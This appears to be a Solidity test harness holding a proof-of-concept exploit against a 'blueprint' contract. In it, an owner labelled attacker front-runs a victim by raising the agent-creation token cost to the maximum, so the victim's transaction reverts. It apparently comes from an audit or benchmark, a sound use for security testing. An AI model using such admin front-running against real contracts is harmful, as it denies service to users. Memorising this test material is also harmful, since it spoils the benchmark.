// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L03_r1 is ExhibitHarness {
    address victim;
    address attacker;

    function exploit() internal override {
        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        // Setup: add payment token, set initial cost, transfer ownership to attacker
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.transferOwnership(attacker);

        // Victim gets tokens and approves blueprint for 200e18 (bounded)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 200e18);

        // Probe before: victim creates agent with fresh projectId1
        bytes32 projectId1 = keccak256("project1");
        bytes memory data1 = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            projectId1,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );
        vm.prank(victim);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Attack: owner (attacker) raises cost to max
        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), type(uint256).max);

        // Probe after: fresh projectId2, victim's tx should revert
        bytes32 projectId2 = keccak256("project2");
        bytes memory data2 = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            projectId2,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );
        vm.prank(victim);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), data2);
        assertFalse(okAfter, "after probe should revert");
    }
}
